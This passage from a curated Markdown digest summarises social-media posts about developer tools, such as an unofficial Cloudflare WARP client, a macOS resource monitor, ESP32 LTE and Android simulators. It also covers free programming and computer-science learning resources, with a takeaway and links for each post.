  - **Essence:** AmritNigam2 says Cloudflare's 1.1.1.1 WARP app is not available in India. He found a free way to use WARP on an iPhone with open-source tools: no jailbreak and no App Store region change. It also works with Mac, Windows and Linux. The steps: install wgcf (the unofficial WARP CLI, ViRb3/wgcf) and qrencode. Run 'wgcf register' and 'wgcf generate --keepalive'. Make a QR code with 'qrencode -o warp.png -s 10 -r wgcf-profile.conf'. Scan it in the WireGuard iOS app. On Windows, install both tools with winget. On Linux, download the wgcf binary and run the same commands. The post has 98 bookmarks and 11.7K views. Replies give other ways: change the App Store region for the download, or get the …
  - **Takeaway:** wgcf is unofficial, so Cloudflare can change or block it. Check the terms of use first.
  - **Try it:** [github.com/ViRb3/wgcf](github.com/ViRb3/wgcf) · [one.one.one.one](one.one.one.one) · [apps.apple.com/in/app/wireguard/id1441195209](apps.apple.com/in/app/wireguard/id1441195209)
  - 🏷 cloudflare-warp, wireguard, wgcf, ios, india
- **[raster: scrub back to a CPU spike on macOS and see which apps jumped](https://x.com/izadoesdev/status/2134241480604610987)**  
  `Iza` · `2026-12-19` · `21 replies · 4 reposts · 187 likes · 74 bookmarks · 6,201 …`
  - **Essence:** izadoesdev built raster because his Mac looks innocent as soon as he opens Activity Monitor. You can scrub back in time to a CPU spike and see which apps jumped. The app is 1.96 MB and includes a full CLI made for agents. The GitHub description reads: native macOS resource monitor for local apps and remote devices over SSH, built with Rust (MIT, 21 stars). Replies call it a 'dashcam for the CPU'. Other readers link similar tools: systo (MohammedIbrahim8887/systo) and Argus (Ray-lea/Argus, a task manager for Windows). One reader tells the author to cut the AI fluff from the README.
  - **Takeaway:** A useful gap in Activity Monitor: history. Check the first release before you give it system access.
  - **Try it:** [github.com/izadoesdev/raster](github.com/izadoesdev/raster) · [github.com/MohammedIbrahim8887/systo](github.com/MohammedIbrahim8887/systo) · [github.com/Ray-lea/Argus](github.com/Ray-lea/Argus)
  - 🏷 macos, resource-monitor, rust, cpu-spikes, cli-for-agents
- **[NoModem: LTE on a $5 ESP32-S3 with no modem chip and no SIM card](https://x.com/vincent_koc/status/2134473088930844846)**  
  `Vincent Koc` · `2026-12-20` · `46 replies · 58 reposts · 1,012 likes · 753 bookmarks · …`
  - **Essence:** vincent_koc says it is wild that $5 ESP32 chips can now act as an LTE device with an eSIM. He also found that you can unlock them to sense motion from Wi-Fi signals, which can see through walls, a good fit for agent automation. The repository is jonathanmuller/NoModem (AGPL-3.0, 10.7K stars): LTE on a $5 ESP32-S3 where the Wi-Fi radio becomes a software-defined radio. A reply links a second repository, HeroesLament/newmodem. In the thread, he adds tools that stream data from the radio bands, with an adaptive UI that works on tiny screens, and asks people to share their builds. Replies joke that the FCC will notice. One reader asks if this solves a tiny USB-C tether for a Mac.
  - **Takeaway:** Impressive demo. Radio rules apply: do not transmit on licensed bands without authorization. See also the RuView post.
  - **Try it:** [github.com/jonathanmuller/NoModem](github.com/jonathanmuller/NoModem) · [github.com/HeroesLament/newmodem](github.com/HeroesLament/newmodem)
  - 🏷 esp32, lte, software-defined-radio, wifi-sensing, hardware
- **[klint: hooks and repo-wide rules that stop agent code from becoming 40-argument functions](https://x.com/rchardkovacs/status/2134614012801307133)**  
  `Richard Kovacs` · `2026-12-20` · `4 reposts · 25 likes · 100 bookmarks · 7,103 views`
  - **Essence:** markessien says that after weeks of coding with the Claude Code UI, he opened VS Code and found functions with over 40 arguments and tangled loops. rchardkovacs replies that this happens because you have no hooks and no repo-wide deterministic policy rules. He solved it months ago, and the fix costs nothing. He suggests klint, 'the bridge between vibe coding and agentic engineering' (konvert7/klint, MIT). He admits that business logic is not always correct, but you can prevent unreadable and complex code. klint is a small project (11 stars, last push 15 Dec).
  - **Takeaway:** The point is right: enforce code shape with hooks and lint rules, not with prompts. Try klint or write your own rules.
  - **Try it:** [github.com/konvert7/klint](github.com/konvert7/klint)
  - 🏷 klint, hooks, lint-rules, vibe-coding, code-quality
- **[apksim: run Android APKs on an Apple Silicon Mac, 4x faster and 15x lighter than the emulator](https://x.com/Lexleontiev/status/2134758513314238466)** 🎬 ⭐  
  `Alexey Leontyev` · `2026-12-20` · `34 replies · 168 reposts · 1,898 likes · 2,216 bookmarks · …`
  - **Essence:** Lexleontiev tested the new Android simulator (apksim) for days and calls it a gem for multi-agent development: 4x faster and 15x lighter than the standard emulator, with several simulators in parallel. Mac steps (Apple Silicon only): brew tap android/tap, brew install android-cli, android update, set ANDROID_CLI_APKSIM=1, then run 'android apksim -- app.apk'. The first launch downloads about 600 MB. Linux (x86_64) uses the install script from dl.google.com/android/cli. He notes that it is not announced yet and asks for its roadmap. csinco replies 'Thanks for giving it an early go. Anything we can improve?' Another reader says the original aglose/apksim project is faster and lighter …
  - **Takeaway:** Good for parallel agent test runs. It is off by default and not officially announced, so expect change.
  - **Try it:** [github.com/aglose/apksim](github.com/aglose/apksim)
  - 🏷 android, apksim, simulator, multi-agent, apple-silicon
- **[HeyPCB open-sources an Oura-style smart ring, down to the circuit boards](https://x.com/justinplaygame/status/2134761467333484557)** 🎬  
  `Justin Kim` · `2026-12-20` · `182 replies · 653 reposts · 6,326 likes · 7,100 bookmarks · …`
  - **Essence:** justinplaygame posts that HeyPCB open-sources a smart ring inspired by the Oura Ring 4. It includes editable PCBs, CAD, assembly files and a charging dock. You can fork and edit everything in the browser at heypcb.ai/ring. The linked HeyPCB article, 'Design Your Own Oura Ring', notes that nearly half the ring is battery and the other half is a computer. Readers love the custom PCBs. One bought a $30 Shenzhen ring with a microphone and wrote his own firmware and app, so the ring is a voice link to his phone agent. Another asks for a microphone in the ring so he can talk to his agents. The post has 7.1K bookmarks and 1.1M views.
  - **Takeaway:** A full open reference for a wearable. The microphone request shows the next idea people want.
  - **Try it:** [heypcb.ai/ring](heypcb.ai/ring)
  - 🏷 open-hardware, smart-ring, pcb, heypcb, wearables
- **[RuView: open-source Wi-Fi 'human radar' (110K stars), with one reader calling it slop](https://x.com/beamnxw/status/2135057924972286377)**  
  `beamnxw` · `2026-12-21` · `113 replies · 279 reposts · 4,015 likes · 9,716 bookmarks · …`
  - **Essence:** beamnxw posts that it is open source ('Holy f*ck') with github.com/ruvnet/RuView and says to send it to your AI agent and ask it to turn your Wi-Fi into a human radar. The repository (MIT, about 110K stars) says it turns commodity Wi-Fi signals into real-time spatial intelligence and vital-sign monitoring. A YouTube video, 'The Secret Surveillance System in Your WiFi', is in the thread. Reactions: one reader says it is pure slop and that he lost a whole day on it. Another wants a physical off switch before he gives it to an agent. The author replies that he wants to know exactly when it senses. The post has 9.7K bookmarks and 792K views.
  - **Takeaway:** Big star count, mixed proof. One reader says he lost a day on it, so run it on test hardware. See also NoModem.
  - **Try it:** [github.com/ruvnet/RuView](github.com/ruvnet/RuView) · [youtu.be/oBDX_dPvq4A](youtu.be/oBDX_dPvq4A)
  - 🏷 wifi-sensing, ruview, privacy, open-source, surveillance
- **[What replaces Claude artifacts for non-developers? A 473-reply thread (and thinkbench)](https://x.com/ellis1/status/2135142349995147540)**  
  `ellis` · `2026-12-21` · `2 replies · 21 likes · 25 bookmarks · 18.4K views`
  - **Essence:** abettertake asks what third-party tool can replace Claude 'artifacts' so non-developers can make docs, charts and slides that look good (he wants to leave Claude at his company). ellis1 answers with his tool thinkbench and says he will add HTML sheets quickly if needed. The parent thread has 473 replies. Top answers: make static HTML files you can share on Slack or Drive (MarkovMagnifico, 256 likes), pages in Grok Bot, canvases in Cursor, Hermes Agent from Nous Research, and open-artifacts (openartifactsai/open-artifacts: open, model-agnostic artifacts saved as local plain files for slides, UI, sheets, docs and more). Another reader promotes Glass Apps from Ramp. ChatGPT has sites, but the …
  - **Takeaway:** No clear winner. The cheapest answer: have the AI write static HTML that people can share.
  - **Try it:** [github.com/openartifactsai/open-artifacts](github.com/openartifactsai/open-artifacts)
  - 🏷 claude-artifacts, alternatives, non-developers, html, thinkbench
- **[gwevans: rules that stop AI-generated UI from looking AI-made, plus a deslop-ui skill](https://x.com/gwevans6/status/2135441238375489556)** ⭐  
  `grant` · `2026-12-22` · `75 replies · 131 reposts · 3,094 likes · 6,427 bookmarks · …`
  - **Essence:** gwevans6 says he corrected AI-made UI over 7,000 times in a year. He had Opus 5.6 read more than 4,000 of his Claude Code sessions to find what he repeats most. Text: delete text the user cannot act on, use one term for each concept, no jargon from the codebase, no slogans, buttons name the exact action ('Create X', not 'Submit'), no eyebrow labels, no zero-padded numbers, no 'word · word' separators. Less UI: show each fact once, delete low-value counts and KPI tiles, use the fewest borders, never a colored left border, badges only for exceptions, no glows, gradients or sparkle icons. Layout: use the proximity principle. Process: for a big redesign, draw about three different options …
  - **Takeaway:** Copy the rules into your own UI skill or rules file. The post has 6.4K bookmarks.
  - **Try it:** [github.com/gwevans/skills](github.com/gwevans/skills)
  - 🏷 ui-design, deslop, claude-code, design-rules, agent-skills
- **[I built Kal, an interpreted programming language from scratch!](https://www.reddit.com/r/IndiaTech/comments/1uf263n/i_built_kal_an_interpreted_programming_language/)**  
  `u/KILLinefficiency` · `2026-06-25` · `↑21 · 13 comments`
  - **Essence:** OP releases v0.1.0 of Kal, a lightweight interpreted language written from scratch in C++ with no third-party dependencies, GPL v3, mixing paradigms and embeddable into C++, Python and JavaScript; he ships a website and GitHub repo and asks for stars. Replies ask whether it was a team effort — OP says he's a solo dev and that this first release took four years with no libraries and no AI — plus what Kal is good for today (CLI tools and embedding) and what the long-term goal is (still being defined). Commenters are impressed by the codebase at a glance, with one reminiscing about dreaming of writing his own OS, and the thread's tone is supportive rather than critical.
  - **Takeaway:** A four-year solo, no-AI, no-dependency language implementation released as alpha — a rare depth-over-hype project post worth studying for how to launch a dev tool.
  - **Try it:** [kal-lang.vercel.app](https://kal-lang.vercel.app/) · [github.com/KILLinefficiency/Kal](https://github.com/KILLinefficiency/Kal)
  - 🏷 programming-language, open-source, cpp, side-project, release
- **[My dad's full phone storage issue became my first open-source project](https://www.reddit.com/r/Btechtards/comments/1u76u1t/my_dads_phone_storage_issue_accidentally_turned/)**  
  `u/Cuber2113` · `2026-06-16` · `↑66 · 14 comments`
  - **Essence:** OP's dad asked him to free up Android storage; watching OpenMTP take four minutes just to show folder sizes annoyed him enough to investigate, and SocketSweep was born — a tool that skips MTP entirely by pushing a native C++ daemon over ADB, scanning the filesystem directly and visualizing results in a Rust/Tauri desktop app, architecture inspired by scrcpy; it's around 50 GitHub stars. Replies validate the pain ('MTP is such a pain'), ask if it runs without Developer Mode (no — ADB/USB debugging required), and discuss how he got stars (shared in communities plus organic finds from equally frustrated MTP users) and overlap with SD Maid (on-device vs his desktop-first approach). Commenters …
  - **Takeaway:** A concrete pattern for finding open-source ideas: take a daily annoyance, delete the legacy protocol (MTP), and ship a cross-language tool people already search for.
  - **Try it:** [github.com/VishnuSrivatsava/SocketSweep](https://github.com/VishnuSrivatsava/SocketSweep)
  - 🏷 android, open-source, mtp, rust-tauri, dev-tool
- **[I got tired of copy-pasting LeetCode solutions, so I built this](https://www.reddit.com/r/LeetcodeDesi/comments/1qvepw5/i_got_tired_of_copypasting_leetcode_solutions_so/)**  
  `u/NeelBansal` · `2026-02-04` · `↑119 · 20 comments`
  - **Essence:** OP was grinding LeetCode for internships and kept forgetting solved problems, so he built Leetion, a free Chrome extension that pushes each solved problem into a Notion database — name, difficulty, tags, solution code, spaced-repetition review date and self-rated confidence — plus a website and Firefox add-on, with no accounts or paid tiers. Replies are enthusiastic ('downloading this', 'I had this exact idea but couldn't finish it vibe-coding'), one user points out the site claims open source in the header but 'soon to be open source' in the footer and asks for a GitHub link, and someone offers the counterpoint that you can already see solutions via LeetCode's submissions tab. OP answers …
  - **Takeaway:** A niche but validated tool: spaced-repetition review for problems you've solved, distributed free as a browser extension — plus useful signal on what makes such launches land.
  - **Try it:** [leetion.dev](https://leetion.dev/) · [chromewebstore.google.com/detail/leetion-leetcode-to …](https://chromewebstore.google.com/detail/leetion-leetcode-to-notio/jecnakakffleikibkbkdchdipmgeahpm?hl=en&authuser=0) · [addons.mozilla.org/en-GB/firefox/addon/leetion](https://addons.mozilla.org/en-GB/firefox/addon/leetion/)
  - 🏷 chrome-extension, leetcode, notion, spaced-repetition, side-project
- **[Build a compiler to solve Anthropic's interview challenge — 129.9x speedup](https://www.linkedin.com/feed/update/urn:li:activity:7482483380354207744)**  
  `Fei Peng` · `2026-07-13` · `♥927 · 10 comments · 21 reposts`
  - **Essence:** Anthropic published a take-home in Feb 2026 — minimize cycle count for a tree-traversal plus hash workload on a simulated VLIW SIMD machine, intended to be optimized by candidates collaborating with an LLM — and Fei Peng went a different route: he built a general optimizing compiler for that VLIW target, using no benchmark-specific or algorithm-level tricks, just classic loop unrolling, common-subexpression elimination and dead-code elimination. Result: 1137 cycles, a 129.9x speedup over baseline. Replies geek out — one calls it a faithful Larsen-Amarasinghe (superword-level parallelism) implementation, another says they'd have built an LLVM backend for the Python VM — and the post drew 927 …
  - **Takeaway:** An elegant 'beat the take-home by generalizing' move: instead of hand-tuning one program, compile the whole machine class — with the full technique write-up on GitHub.
  - **Try it:** [github.com/fiigii/ai-comp](https://github.com/fiigii/ai-comp)
  - 🏷 compiler-optimization, vliw, anthropic, interview-challenge, code-generation
- **[Repowise indexes your codebase once so agents stop rediscovering it](https://www.reddit.com/r/BestGitHubRepos/comments/1x0sa3u/repowise_understand_your_codebase_without_paying/)** ⭐  
  `u/company_url_finder` · `2026-10-08` · `↑615 · 19 comments`
  - **Essence:** Repowise builds a local index of code, call graph, git history, tests, docs and design decisions, then answers the questions agents keep re-deriving: what calls this, what breaks if I change it, what is dead, which tests should run, and why it was built this way. Graph, risk, health, tests and dead-code analysis make zero LLM calls and need no API key; the repo is AGPL-3.0 or commercial, self-hosted, and parses 26 languages. It also generates a wiki per module, checks Markdown references against the tree, mines ADRs and WHY comments with staleness flags, computes bus factor and suggested reviewers, and does symbol-level blast-radius analysis. Setup is an MCP paste-in: read …
  - **Takeaway:** A strong complement to a coding agent's context window: deterministic repo knowledge that is indexed once and reused, not re-read on every prompt.
  - **Try it:** [github.com/repowise-dev/repowise](https://github.com/repowise-dev/repowise) · [docs.repowise.dev/setup.md](https://docs.repowise.dev/setup.md) · [repowise.dev](https://repowise.dev/)
  - 🏷 codebase-index, mcp, call-graph, code-review, repowise

</details>

<a id="programming-cs-learning"></a>

## Programming & CS Learning (53)

<details><summary><b>Show 53 entries</b> — Courses, playlists, books, tutorials, CS concepts (DB, OS, systems, ML theory), learning roadmaps</summary>

- **[Honeypot fields: a fake hidden input that catches bots](https://x.com/CodeWithTamara/status/2100940633896604051)**  
  `Tamara Martinović` · `2026-09-18` · `73 replies · 44 reposts · 1.2K likes · 82.9K views · 356 …`
  - **Essence:** Tamara discovers honeypot fields on website forms: add a fake input, hide it from humans, let bots enthusiastically fill it in - a value means reject, empty means a real person. Her thread chats with repliers about hiding it properly and it being the first line of defense she didn't know existed. Replies add real-world nuance: chrome autofill once filled their 'company' trap field and bounced real people for a week (use a name autofill won't recognise and hide it offscreen), CAPTCHAs also measure solve time and mouse movement, hidden fields can't stop JS-aware bots, and bot traffic now outnumbers human on some sites; 1,188 likes and 356 bookmarks.
  - **Takeaway:** A beginner-friendly web-security classic with practical autofill gotchas - a quick teach-in for form design.
  - 🏷 web-security, forms, bot-prevention, honeypot
- **['Backend from First Principles': 26-chapter interactive reference](https://x.com/suraj_sharma14/status/2093375557887025536)** ⭐  
  `Suraj Sharma` · `2026-08-28` · `45 replies · 176 reposts · 1.5K likes · 129.8K views · 3.5K …`
  - **Essence:** Suraj Sharma posts 'this is what learning backend engineering should have looked like' - a 26-chapter interactive reference (backend-from-first-principle.vercel.app) running from HTTP and routing through databases, caching and Kafka to production deployment, with notes, diagrams and runnable Go and Python examples. His thread pivots to promotion: build a ReAct loop with explicit think-act-observe steps, cap agents at max_iterations=10, enforce Pydantic schemas on every tool call, and build a tool registry with 5+ tools. Replies say engineering education teaches how, not why, others recognize it's based on the backend principles playlist and ask for more resources; 1,547 likes and 3,511 …
  - **Takeaway:** A heavily-saved free backend reference (26 chapters, runnable examples) plus an agent-building checklist.
  - **Try it:** [backend-from-first-principle.vercel.app](https://backend-from-first-principle.vercel.app)
  - 🏷 backend, learning-resource, reference, system-design
- **[Learn inference engineering by building an engine around an open model](https://x.com/avrldotdev/status/2093615477411160135)** ⭐  
  `avrl ☘` · `2026-08-29` · `42 replies · 123 reposts · 2.4K likes · 76.9K views · 2.1K …`
  - **Essence:** avrl's roadmap to becoming cracked at inference engineering by end of year: download any open-weights model and build an inference engine around it, which forces you to learn CUDA, GPU kernels, resource allocation, parallelism, LLM internals and a lot of math. His thread admits it's a painful journey but rewarding, shares resources, and says to fire multiple concurrent requests to watch token scheduling, KV cache and prefilling behave - 'you don't learn inference by calling APIs'. Replies agree building from scratch is where the real learning happens (KV cache management, batching, GPU memory), one asks if inference engineering is the new web dev; 2,413 likes and 2,127 bookmarks.
  - **Takeaway:** A concrete, project-first path into inference engineering - increasingly a distinct career track.
  - 🏷 inference-engineering, cuda, llm-internals, learning-roadmap
- **[JAX 'How to Scale Your Model' - best free scaling resource](https://x.com/philhchen/status/2089505074565583171)**  
  `Phil Chen` · `2026-08-18` · `1 reply · 10 reposts · 123 likes · 12.6K views · 282 …`
  - **Essence:** Phil Chen points to jax-ml.github.io/scaling-book as the best free resource for scaling models (attached card reads 'How to Scale Your Model'). The single captured reply asks whether to prefer it or the inference engineering book from Philip; 123 likes and 282 bookmarks on 12.6K views.
  - **Takeaway:** A free, high-quality reference for large-model training math and systems - a staple for ML engineers.
  - **Try it:** [jax-ml.github.io/scaling-book](https://jax-ml.github.io/scaling-book/)
  - 🏷 ml-systems, model-scaling, jax, learning-resource
- **[Elliot's CUDA course on freeCodeCamp hits 500K views](https://x.com/elliotarledge/status/2034501399149727799)**  
  `Elliot Arledge` · `2026-03-19` · `22 replies · 77 reposts · 1.6K likes · 149.9K views · 822 …`
  - **Essence:** Elliot celebrates his CUDA course on freeCodeCamp passing half a million views. His thread links the video and lists what you should know at a minimum to pass hands-on technicals - softmax, gemv, gemm, attention, topk kernels plus end-to-end system optimization - admitting the video was a major mess up and asking whether to redo it, and that connections help most. Replies ask which CUDA course, thank him for the intro that started their GPU journey, and note people complained his face blocked the lecture; 1,636 likes and 822 bookmarks.
  - **Takeaway:** Milestone plus the kernel checklist interviewers expect from a popular free CUDA course.
  - 🏷 cuda, gpu-programming, course, interview-prep
- **[Covering PlanetScale's 'principles of extreme fault tolerance'](https://x.com/mehulmpt/status/2023443425224466578)**  
  `Mehul Mohan` · `2026-02-16` · `4 replies · 20 reposts · 365 likes · 22.9K views · 235 …`
  - **Essence:** Mehul Mohan covers PlanetScale's 'principles of extreme fault tolerance' blog, saying love it or hate it, the PlanetScale folks know databases and availability, and drops a video; Sam Lambert quote-tweets it as 'the backend that never goes down'. Replies ask him to stream on YouTube more, argue fault tolerance is a necessity rather than a choice given the complexity of modern systems (one cites their own app's database crashes), and joke 'so no more supabase then'; 365 likes and 235 bookmarks.
  - **Takeaway:** An entry point into PlanetScale's availability playbook - a good systems-design reference in video form.
  - 🏷 fault-tolerance, databases, planetscale, system-design
- **[aimlroadmap.com - 'im not even kidding, try it'](https://x.com/lochan_twt/status/2021435884156125393)**  
  `spidey` · `2026-02-11` · `7 replies · 11 reposts · 275 likes · 17.5K views · 279 …`
  - **Essence:** spidey simply says 'im not even kidding try: aimlroadmap.com'. Replies call the feedback perfect, suggest adding a crypto wallet address to the buy-me-a-coffee section for sponsors, congratulate him, and ask whether he's Telugu; 275 likes and 279 bookmarks on 17.5K views.
  - **Takeaway:** A well-received free AI/ML roadmap site - bookmark-worthy as a learning path.
  - **Try it:** [aimlroadmap.com](https://aimlroadmap.com)
  - 🏷 learning-roadmap, ai-ml, open-resource
- **[backprop.site/learning-ai - free curated AI learning path](https://x.com/lochan_twt/status/2020771921181413556)** ⭐  
  `spidey` · `2026-02-09` · `58 replies · 313 reposts · 3.9K likes · 369.1K views · 7.2K …`
  - **Essence:** spidey drops a free link, backprop.site/learning-ai, a curated AI learning path. His thread adds a contact email. Replies ask how to reach him, suggest listing it on onedb.net, tease the .site domain, and debate the content itself - one says finish a course to 80% plus a project or you'll forget it, another argues it's fine for applied roles but not research engineering at big companies, someone notes it covers RAG via a framework playlist but not building RAG from scratch; 3,850 likes and 7,210 bookmarks on 369K views.
  - **Takeaway:** An extremely-saved free AI curriculum - plus the criticism separating applied learning from research prep.
  - **Try it:** [backprop.site/learning-ai](https://backprop.site/learning-ai)
  - 🏷 learning-resource, ai-curriculum, roadmap, free
- **[8 projects over tutorials: password manager, URL shortener, scraper...](https://x.com/vivoplt/status/2011682593239155017)** ⭐  
  `Vivo` · `2026-01-15` · `62 replies · 309 reposts · 3.8K likes · 211.5K views · 5.3K …`
  - **Essence:** Vivo's list says don't overcomplicate it: build a password manager (file handling, hashing), URL shortener (routing, IDs, persistence), Todo app with deadlines (CRUD, state), web scraper (requests, parsing, rate limits), CLI expense tracker (logic, files, edge cases), log analyzer (files, timestamps, patterns), a simple recommender using similarity rules (not ML magic) and an email automation script (SMTP, scheduling) - 'Projects. Not tutorials.' His thread reiterates projects over tutorials, master basics then scale. Replies endorse the simplification and add that a chat app introduces WebSockets; 3,809 likes and 5,262 bookmarks.
  - **Takeaway:** The most-saved beginner project syllabus in this batch - a ready-made learning plan.
  - 🏷 beginner-projects, learning, backend, portfolio
- **[He built an ML library from scratch in C, in neovim, in 2:26 hours](https://x.com/Hesamation/status/2007798250791956775)**  
  `ℏεsam` · `2026-01-04` · `131 replies · 576 reposts · 12.4K likes · 716K views · 5K …`
  - **Essence:** Hesamation posts a video of someone implementing a machine learning library from scratch in C using neovim in just 2:26 hours - 'if you want to feel stupid today watch this'. His thread jokes that he's writing C faster than people write their prompts and 'you must suffer before you grow'. Replies joke we've been writing poetry while he does surgery, ask where Claude Code is, compare it to driving a Mustang among Teslas - doing it for fun and learning rather than practicality - and note how solved OCR is; 12,361 likes and 5,014 bookmarks on 716K views.
  - **Takeaway:** A motivational from-scratch classic - a reminder of the fundamentals underneath the AI tooling.
  - 🏷 from-scratch, c-language, machine-learning, neovim
- **[MIT's Street Fighting Mathematics - guessing without proofs](https://x.com/Riazi_Cafe_en/status/2006638523605201062)**  
  `Math Cafe` · `2026-01-01` · `33 replies · 670 reposts · 5.9K likes · 458.1K views · 6.6K …`
  - **Essence:** Math Cafe recommends MIT's 'Street Fighting Mathematics', a course that teaches the art of guessing results and solving problems without doing a proof or an exact calculation, with the OCW link to the readings. Replies praise it, note that 'without doing a proof' makes every pure math PhD twitch but it's how most real engineering actually happens, one says it's great for betting, another filed it in saved and doubts they'll ever get to it, and one posts a working PDF link when the original dies; 5,865 likes and 6,645 bookmarks on 458K views.
  - **Takeaway:** A cult-favorite free course on estimation and sanity-checking math - hugely saved engineering-intuition material.
  - 🏷 math, estimation, mit-ocw, learning-resource
- **['Three Easy Pieces' should be required in every CS course](https://x.com/PriyanshuP1405/status/1990285256336015563)**  
  `Priyanshu Priyank` · `2025-11-17` · `2 replies · 2 reposts · 72 likes · 6.3K views · 88 bookmarks`
  - **Essence:** Priyanshu quote-tweets Kshitij's video on books for C++ and design patterns for quant roles and says Three Easy Pieces should be a must-book for all CS courses, replying 'yes' when asked which one he means. Replies ask whether he means the concurrency volume and say it would make people familiar with everything from CPUs to operating systems; 72 likes and 88 bookmarks.
  - **Takeaway:** A cosign of OSTEP as the foundational CS text - a quick pointer for core systems learning.
  - 🏷 operating-systems, books, cs-education
- **[Bidirectional Dijkstra - the 'weird' shortest-path optimization](https://x.com/prajdabre/status/1987476606139633789)**  
  `Raj Dabre` · `2025-11-09` · `1 reply · 66 likes · 6.8K views · 27 bookmarks`
  - **Essence:** Raj Dabre replies 'Not weird. It's called bidirectional Dijkstra. Reduces branch out by a bit' and links a Medium explainer on Understanding Bidirectional Dijkstra's Algorithm. The single reply says they came to comment 'Brilliant' on the original post but now have to read the article; 66 likes and 27 bookmarks.
  - **Takeaway:** A quick pointer to a classic graph optimization with an accessible explainer.
  - 🏷 graphs, dijkstra, algorithms
- **[Study what pd.read_excel() does under the hood](https://x.com/Thevesh/status/1985255462506213545)**  
  `Thevesh` · `2025-11-03` · `6 likes · 4.9K views · 6 bookmarks`
  - **Essence:** Thevesh's exercise for people using Python + Excel files: study what pd.read_excel() does under the hood - a great intro to the rabbit hole of passing data with tightly-coupled metadata (in this case metadata describing styling rather than the data). No discussion is captured; 6 likes and 6 bookmarks on 4.9K views.
  - **Takeaway:** A neat teaching prompt for understanding data/metadata coupling in real file formats.
  - 🏷 pandas, python, excel, data-engineering
- **[How do hundreds of X machines agree on what 'now' means?](https://x.com/tusharamasingh/status/1984857822538985891)**  
  `Tusharsingh Baghel` · `2025-11-02` · `1 repost · 4 likes · 690 views · 2 bookmarks`
  - **Essence:** Tusharsingh asks what 11:09 even means for the hundreds of machines running X - each node has its own sense of time, some late, some in the future, yet they all somehow agree on 'now' - and links the thread he wrote on how it happens. The quoted post shows it's Day 16 of breaking down system design components from Kleppmann's Designing Data-Intensive Applications: Chapter 8, The Trouble with Distributed Systems Part 2 on unreliable clocks - if networks lie about who's alive, clocks lie about when things happened (an 8-part thread). No discussion was captured (original discussion unavailable: tweet thread fetch failed); 4 likes and 2 bookmarks.
  - **Takeaway:** Part of a solid DDIA chapter-by-chapter series - the clock-sync explainer is the keepable piece.
  - 🏷 distributed-systems, ddia, clocks, system-design
- **[TensorTonic: learn ML by building - LeetCode-style plus paper replication](https://x.com/prathamgrv/status/1983481714233262193)** ⭐  
  `pdawg` · `2025-10-29` · `120 replies · 245 reposts · 2.4K likes · 163.8K views · …`
  - **Essence:** pdawg launches TensorTonic, a platform to actually learn ML by building it: practice ML algorithms in LeetCode style, replicate cutting-edge ML papers, and prepare with company-wise AI interview questions plus blogs - v1 is out, website link in comments. His thread thanks early users and promises to gradually add more SOTA papers to implement from scratch. Replies are glowing - one used it immediately and asks for completion marks on solved problems, others call it superb and ask for more problems and papers; 2,415 likes and 2,741 bookmarks on 163K views.
  - **Takeaway:** A practice platform at the intersection of ML learning and interview prep - the paper-replication angle is differentiated.
  - 🏷 machine-learning, practice-platform, paper-implementation, interview-prep
- **[Favorite free CS book + a tip: fountain pens make you take notes](https://x.com/CTankie1917/status/1982230520189591891)**  
  `Wumao Tankie / Garden Hater / Jungle …` · `2025-10-25` · `1 reply · 3 reposts · 33 likes · 8.3K views · 90 bookmarks`
  - **Essence:** The commenter asks for the list of topics a curriculum will cover and shares a favorite free book hosted at cs.cornell.edu/jeh/book.pdf. His thread adds an unrelated tip: use fountain pens and fountain-pen-quality notebooks - since he was going to mess with them anyway, he ended up taking many more notes and it made grad school about 5x more enjoyable. The single reply says the curriculum is almost done, coming soon; 33 likes and 90 bookmarks.
  - **Takeaway:** A free textbook pointer plus a surprisingly effective note-taking tip (fountain pens increase note volume).
  - 🏷 free-textbook, cs-education, note-taking
- **[CMU Advanced Algorithms course: 285-page free notes](https://x.com/debasishg/status/1966079825010983078)**  
  `Debasish (দেবাশিস্) Ghosh 🇮🇳` · `2025-09-10` · `2 replies · 464 likes · 31.1K views`
  - **Essence:** Quoting Math Cafe's link to Carnegie Mellon's Advanced Algorithms notes PDF, OP praises the course design: it starts with classical algorithms, ends with modern ones tied to online algorithms and machine learning, and uses an interlude for the glue concepts connecting them, all backed by a 285-page set of notes. Only two replies and no substantive discussion were captured.
  - **Takeaway:** Pointer to a free, well-structured advanced-algorithms curriculum with a big notes PDF.
  - 🏷 algorithms, cmu, course notes, free education
- **[Bored? Build your own git, database, Redis, neural net, OS](https://x.com/code_kartik/status/1962586954161365105)** ⭐  
  `Kartik` · `2025-09-01` · `54 replies · 7K likes · 334.9K views`
  - **Essence:** OP posts a list of hands-on 'build your own' resources: git, a database, Redis, neural networks and an operating system, saying 'I can keep going'. The self-thread just adds encouraging nudge replies; discussion adds 'build your js framework' and the observation that finishing half the list would outlearn most computer science grads, while readers joke it spoiled their next four weekends and one says they are currently building git from scratch.
  - **Takeaway:** Best-in-class learn-by-building roundups - the kind of list people bookmark and never open.
  - **Try it:** [wyag.thb.lt](https://wyag.thb.lt) · [build-your-own.org/database](https://build-your-own.org/database/) · [build-redis-from-scratch.dev/en/introduction](https://build-redis-from-scratch.dev/en/introduction) · [sausheong.github.io/posts/how-to-build-a-simple-arti …](https://sausheong.github.io/posts/how-to-build-a-simple-artificial-neural-network-with-go/)
  - 🏷 build from scratch, systems programming, learning projects, git, databases
- **[The mathematics of Google search: a PageRank deep dive](https://x.com/karancl/status/1962491162113269886)**  
  `karan` · `2025-09-01` · `15 replies · 1.1K likes · 58.8K views`
  - **Essence:** OP shares a deep dive into the mathematics behind Google search (PageRank) and follows up with links to three articles: a Cornell lecture, Stanford's CS54n PageRank handout, and QuantEcon's eigenvalue chapter, signing off 'love this!'. Replies recommend the highly-cited book Google's PageRank and Beyond (PDF shared), praise the math as the line between 'technicians and tacticians', and ask whether the basis of PageRank is Markov chains.
  - **Takeaway:** Compact bundle of PageRank learning material plus a classic textbook pointer in replies.
  - 🏷 pagerank, linear algebra, search algorithms, math
- **[22 data structures to implement from a CS curriculum](https://x.com/ChShersh/status/1960609256681431281)** ⭐  
  `Dmitrii Kovanikov` · `2025-08-26` · `55 replies · 2.2K likes · 597.3K views`
  - **Essence:** Responding to a trending debate, OP lists 22 data structures worth hand-implementing, from linked list and dynamic array through AVL/red-black/B-trees, segment trees, heavy-light decomposition, link-cut trees, DSU and suffix structures; the post itself quotes his own earlier 'Haven't y'all already done all that during your CS curriculum?'. The self-thread adds bonus points for doing them in C++, a follow-up algorithms list, that he did C++ and Java at uni and later reimplemented half in Haskell, and that it spanned six terms. Replies ask whether C or Haskell teaches computer thinking better, whether this is really one term, and where quadtree is.
